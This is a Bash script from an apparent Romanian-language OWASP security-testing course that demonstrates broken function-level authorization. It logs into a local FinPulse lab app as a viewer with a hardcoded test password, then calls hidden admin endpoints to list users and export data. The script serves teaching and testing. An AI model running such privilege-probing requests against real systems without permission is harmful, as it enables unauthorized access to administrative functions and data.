#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Sesiunea 1 · Rolul viewer apelează funcții de admin ascunse în UI (BFLA)
# Rulează DOAR pe laboratorul local FinPulse. BASE implicit: http://localhost:3000
set -u
BASE="${BASE:-http://localhost:3000}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "$HERE/../_lib.sh" ] && source "$HERE/../_lib.sh"
# login <email> <parola> -> afișează token-ul (fallback dacă _lib.sh lipsește)
type login >/dev/null 2>&1 || login() { curl -s -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'; }
step() { printf 'qa@finpulse-lab:~$ %s\n' "$1"; eval "$1"; printf '\n'; }
# date curate la fiecare rulare (POST /__lab/reset, doar localhost)
type lab_reset >/dev/null 2>&1 && lab_reset

step 'VIEWER=$(login vera@alpha.finpulse.test '\''Viewer#2026'\'')'
step 'curl -s -o /dev/null -w "GET  /api/v1/admin/users  -> %{http_code}\n" "$BASE/api/v1/admin/users" -H "Authorization: Bearer $VIEWER"'
step 'curl -si -X POST "$BASE/api/v1/admin/export" -H "Authorization: Bearer $VIEWER" | sed -n "1p;/^[Cc]ontent-[Tt]ype/p;/^\r\?$/,\$p" | head -n 8'
